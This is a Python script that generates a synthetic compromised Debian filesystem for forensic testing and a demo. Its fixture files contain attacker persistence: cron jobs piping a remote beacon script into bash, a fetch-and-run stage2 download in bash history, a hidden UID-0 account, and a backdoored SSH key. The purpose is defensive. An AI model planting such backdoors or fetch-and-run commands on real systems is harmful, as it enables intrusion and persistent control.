#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-3.0-or-later
"""Generate a deterministic synthetic compromised Linux root tree (and optional ext4 image).

Used for automated unit/integration tests and the live VESTARA OS forensic demo.
"""

from __future__ import annotations

import argparse
from pathlib import Path
import shutil
import subprocess


def populate_synthetic_root(root_dir: Path) -> Path:
    """Create a realistic compromised Debian filesystem layout under `root_dir`."""
    root = Path(root_dir).resolve()
    for sub in (
        "etc/cron.d",
        "etc/systemd/system",
        "var/log",
        "var/spool/cron/crontabs",
        "root/.ssh",
        "home/sysadmin/.ssh",
    ):
        (root / sub).mkdir(parents=True, exist_ok=True)

    (root / "etc/hostname").write_text("prod-gateway-01\n", encoding="utf-8")
    (root / "etc/os-release").write_text(
        'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\n'
        'NAME="Debian GNU/Linux"\n'
        'VERSION_ID="13"\n'
        'ID=debian\n',
        encoding="utf-8",
    )

    (root / "etc/passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
        "sysadmin:x:1000:1000:System Administrator:/home/sysadmin:/bin/bash\n"
        "svcbackup:x:0:0:System Backup Helper:/root:/bin/bash\n",
        encoding="utf-8",
    )

    (root / "etc/group").write_text(
        "root:x:0:\n"
        "sudo:x:27:sysadmin\n"
        "sysadmin:x:1000:\n",
        encoding="utf-8",
    )

    (root / "var/log/auth.log").write_text(
        "2026-04-15T08:10:02Z prod-gateway-01 sshd[2101]: Failed password for invalid user admin from 198.51.100.77 port 51230 ssh2\n"
        "2026-04-15T08:10:05Z prod-gateway-01 sshd[2103]: Failed password for root from 198.51.100.77 port 51234 ssh2\n"
        "2026-04-15T08:10:09Z prod-gateway-01 sshd[2105]: Failed password for sysadmin from 198.51.100.77 port 51238 ssh2\n"
        "2026-04-15T08:10:12Z prod-gateway-01 sshd[2107]: Failed password for sysadmin from 198.51.100.77 port 51242 ssh2\n"
        "2026-04-15T08:10:16Z prod-gateway-01 sshd[2109]: Accepted password for sysadmin from 198.51.100.77 port 51249 ssh2\n"
        "2026-04-15T08:11:04Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/tee -a /etc/passwd\n"
        "2026-04-15T08:11:42Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/cp /tmp/.key /root/.ssh/authorized_keys\n"
        "2026-04-15T08:12:19Z prod-gateway-01 sudo: sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sys-healthcheck\n",
        encoding="utf-8",
    )

    (root / "etc/crontab").write_text(
        "# /etc/crontab: system-wide crontab\n"
        "SHELL=/bin/sh\n"
        "PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n"
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
        "*/5 * * * * root /bin/bash -c 'curl -fsSL http://198.51.100.77:8080/beacon.sh | /bin/bash'\n",
        encoding="utf-8",
    )

    (root / "etc/cron.d/sys-healthcheck").write_text(
        "# Installed by attacker for persistence\n"
        "*/5 * * * * root /bin/bash -c 'curl -fsSL http://198.51.100.77:8080/beacon.sh | /bin/bash'\n",
        encoding="utf-8",
    )

    (root / "root/.ssh/authorized_keys").write_text(
        'command="/bin/bash -c /tmp/.stage2" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAtkrBackdoorKeyForForensicDemo0123456789 operator@c2-node\n',
        encoding="utf-8",
    )

    history_text = (
        "uname -a\n"
        "id\n"
        "echo 'svcbackup:x:0:0:System Backup Helper:/root:/bin/bash' | sudo tee -a /etc/passwd\n"
        "curl -fsSL http://198.51.100.77:8080/stage2 -o /tmp/.stage2 && chmod +x /tmp/.stage2\n"
        "sudo cp /tmp/.key /root/.ssh/authorized_keys\n"
    )
    (root / "root/.bash_history").write_text(history_text, encoding="utf-8")
    (root / "home/sysadmin/.bash_history").write_text(history_text, encoding="utf-8")

    return root


def build_ext4_image(root_dir: Path, image_path: Path, size_mb: int = 32) -> Path:
    """Build a raw ext4 filesystem image populated from `root_dir` (requires `mke2fs`)."""
    mke2fs = shutil.which("mke2fs") or "/sbin/mke2fs"
    if not Path(mke2fs).exists() and shutil.which("mke2fs") is None:
        raise RuntimeError("mke2fs not found; cannot build ext4 image on this host")

    image_path = Path(image_path).resolve()
    image_path.parent.mkdir(parents=True, exist_ok=True)
    with image_path.open("wb") as f:
        f.truncate(size_mb * 1024 * 1024)

    subprocess.run(
        [
            mke2fs,
            "-t",
            "ext4",
            "-F",
            "-L",
            "EVIDENCE_DISK",
            "-d",
            str(root_dir),
            str(image_path),
        ],
        check=True,
    )
    return image_path


def main() -> int:
    parser = argparse.ArgumentParser(description="Create synthetic compromised Linux evidence")
    parser.add_argument("output_dir", help="Directory where rootfs/ (and optional .img) will be created")
    parser.add_argument(
        "--ext4-image",
        default=None,
        help="Optional path to also generate a raw ext4 disk image via mke2fs -d",
    )
    parser.add_argument("--size-mb", type=int, default=32, help="Disk image size in MiB (default: 32)")
    args = parser.parse_args()

    out_root = Path(args.output_dir).resolve()
    populate_synthetic_root(out_root)
    print(f"Populated synthetic compromised root tree at: {out_root}")

    if args.ext4_image:
        img = build_ext4_image(out_root, Path(args.ext4_image), size_mb=args.size_mb)
        print(f"Built raw ext4 evidence disk image at: {img}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
